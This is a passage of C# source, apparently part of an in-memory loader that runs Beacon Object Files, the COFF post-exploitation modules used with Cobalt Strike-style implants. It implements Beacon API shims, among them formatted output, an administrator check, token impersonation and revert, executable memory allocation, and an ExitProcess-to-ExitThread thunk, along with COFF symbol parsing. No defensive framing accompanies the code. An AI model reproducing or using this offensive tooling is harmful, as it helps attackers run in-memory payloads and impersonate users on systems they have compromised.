                return;
            }
            IntPtr p = new IntPtr(PtrAt(fmt, 0).ToInt64() + used);
            Marshal.WriteByte(p, 0, (byte)(value >> 24));
            Marshal.WriteByte(p, 1, (byte)(value >> 16));
            Marshal.WriteByte(p, 2, (byte)(value >> 8));
            Marshal.WriteByte(p, 3, (byte)value);
            SetInt(fmt, 16, used + 4);
        }

        private static void BeaconFormatPrintf(IntPtr fmt, IntPtr fmtString, IntPtr a1, IntPtr a2, IntPtr a3,
                IntPtr a4, IntPtr a5, IntPtr a6, IntPtr a7, IntPtr a8)
        {
            if (fmtString == IntPtr.Zero)
            {
                return;
            }
            string f = Marshal.PtrToStringAnsi(fmtString);
            IntPtr[] args = new IntPtr[] { a1, a2, a3, a4, a5, a6, a7, a8 };
            string text = Format(f, args);
            byte[] bytes = Encoding.Default.GetBytes(text);
            IntPtr tmp = Marshal.AllocHGlobal(bytes.Length);
            try
            {
                Marshal.Copy(bytes, 0, tmp, bytes.Length);
                BeaconFormatAppend(fmt, tmp, bytes.Length);
            }
            finally
            {
                Marshal.FreeHGlobal(tmp);
            }
        }

        private static IntPtr BeaconFormatToString(IntPtr fmt, IntPtr sizeOut)
        {
            if (sizeOut != IntPtr.Zero)
            {
                Marshal.WriteInt32(sizeOut, IntAt(fmt, 16));
            }
            return PtrAt(fmt, 0);
        }

        private static int BeaconIsAdmin()
        {
            try
            {
                WindowsPrincipal p = new WindowsPrincipal(WindowsIdentity.GetCurrent());
                return p.IsInRole(WindowsBuiltInRole.Administrator) ? 1 : 0;
            }
            catch (Exception)
            {
                return 0;
            }
        }

        private static bool BeaconUseToken(IntPtr token)
        {
            try
            {
                return ImpersonateLoggedOnUser(token);
            }
            catch (Exception)
            {
                return false;
            }
        }

        private static void BeaconRevertToken()
        {
            try
            {
                RevertToSelf();
            }
            catch (Exception)
            {
            }
        }

        private static IntPtr BeaconVirtualAlloc(IntPtr addr, uint size, uint type, uint protect)
        {
            return VirtualAlloc(addr, size, type, protect);
        }

        private static bool BeaconVirtualProtect(IntPtr addr, uint size, uint newProtect, IntPtr oldProtect)
        {
            return VirtualProtect(addr, new UIntPtr(size), newProtect, oldProtect);
        }

        private static bool BeaconVirtualFree(IntPtr addr, uint size, uint freeType)
        {
            return VirtualFree(addr, size, freeType);
        }

        // ---------------- 迷你 printf ----------------
        private static string Format(string fmt, IntPtr[] args)
        {
            if (fmt == null)
            {
                return "";
            }
            StringBuilder sb = new StringBuilder();
            int argIndex = 0;
            for (int i = 0; i < fmt.Length; i++)
            {
                char c = fmt[i];
                if (c != '%')
                {
                    sb.Append(c);
                    continue;
                }
                if (i + 1 >= fmt.Length)
                {
                    sb.Append('%');
                    break;
                }
                i++;
                if (fmt[i] == '%')
                {
                    sb.Append('%');
                    continue;
                }
                bool zero = false, left = false, plus = false;
                while (i < fmt.Length && (fmt[i] == '0' || fmt[i] == '-' || fmt[i] == '+' || fmt[i] == ' ' || fmt[i] == '#'))
                {
                    if (fmt[i] == '0') zero = true;
                    if (fmt[i] == '-') left = true;
                    if (fmt[i] == '+') plus = true;
                    i++;
                }
                int width = 0;
                while (i < fmt.Length && char.IsDigit(fmt[i]))
                {
                    width = width * 10 + (fmt[i] - '0');
                    i++;
                }
                int precision = -1;
                if (i < fmt.Length && fmt[i] == '.')
                {
                    i++;
                    precision = 0;
                    while (i < fmt.Length && char.IsDigit(fmt[i]))
                    {
                        precision = precision * 10 + (fmt[i] - '0');
                        i++;
                    }
                }
                int longCount = 0;
                while (i < fmt.Length && (fmt[i] == 'l' || fmt[i] == 'h'))
                {
                    if (fmt[i] == 'l') longCount++;
                    i++;
                }
                if (i >= fmt.Length)
                {
                    break;
                }
                char conv = fmt[i];
                IntPtr av = argIndex < args.Length ? args[argIndex] : IntPtr.Zero;
                argIndex++;
                string piece;
                switch (conv)
                {
                    case 's':
                        piece = Marshal.PtrToStringAnsi(av);
                        if (piece == null) piece = "(null)";
                        if (precision >= 0 && piece.Length > precision) piece = piece.Substring(0, precision);
                        break;
                    case 'c':
                        piece = ((char)(int)av.ToInt64()).ToString();
                        break;
                    case 'd':
                    case 'i':
                        {
                            long v = av.ToInt64();
                            piece = v.ToString(CultureInfo.InvariantCulture);
                            if (plus && v >= 0) piece = "+" + piece;
                        }
                        break;
                    case 'u':
                        piece = ((uint)av.ToInt64()).ToString(CultureInfo.InvariantCulture);
                        break;
                    case 'x':
                        piece = ((uint)av.ToInt64()).ToString("x", CultureInfo.InvariantCulture);
                        break;
                    case 'X':
                        piece = ((uint)av.ToInt64()).ToString("X", CultureInfo.InvariantCulture);
                        break;
                    case 'p':
                        piece = "0x" + av.ToInt64().ToString("x", CultureInfo.InvariantCulture);
                        break;
                    default:
                        piece = "%" + conv;
                        break;
                }
                if (precision >= 0 && conv != 's' && piece.Length < precision)
                {
                    piece = piece.PadLeft(precision, '0');
                }
                if (width > piece.Length)
                {
                    piece = left ? piece.PadRight(width) : piece.PadLeft(width, zero ? '0' : ' ');
                }
                sb.Append(piece);
            }
            return sb.ToString();
        }

        // ---------------- 原生 API ----------------
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint MEM_RELEASE = 0x8000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint PAGE_READWRITE = 0x04;

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, IntPtr lpflOldProtect);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualFree(IntPtr lpAddress, uint dwSize, uint dwFreeType);
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr GetModuleHandleW(string name);
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr LoadLibraryW(string name);
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr hModule, string name);
        [DllImport("kernel32.dll")]
        private static extern void ExitThread(uint code);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool ImpersonateLoggedOnUser(IntPtr token);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool RevertToSelf();

        private delegate void ExitProcessFn(uint code);
        private static readonly ExitProcessFn exitProcessThunk = ExitProcessThunk;
        private static void ExitProcessThunk(uint code)
        {
            ExitThread(code);
        }

        // ---------------- 小工具 ----------------
        private static int ReadU16(byte[] b, int off) { return b[off] | (b[off + 1] << 8); }
        private static long ReadU32(byte[] b, int off)
        {
            return (uint)(b[off] | (b[off + 1] << 8) | (b[off + 2] << 16) | (b[off + 3] << 24));
        }
        private static int ReadI32(byte[] b, int off) { return (int)ReadU32(b, off); }

        private static string ReadName(byte[] b, int off, int symPtr, int numSymbols)
        {
            int n0 = b[off];
            if (n0 == 0)
            {
                int strOff = ReadI32(b, off + 4);
                int strTable = symPtr + numSymbols * 18;
                if (strTable + strOff < b.Length)
                {
                    int end = strTable + strOff;
                    while (end < b.Length && b[end] != 0)
                    {
                        end++;
                    }
                    return Encoding.ASCII.GetString(b, strTable + strOff, end - (strTable + strOff));
                }
                return "";
            }
            int len = 0;
            while (len < 8 && b[off + len] != 0)
            {
                len++;
            }
            return Encoding.ASCII.GetString(b, off, len);
        }

        private static int Align(int value, int alignment)
        {
            return (value + alignment - 1) / alignment * alignment;
        }
    }
}
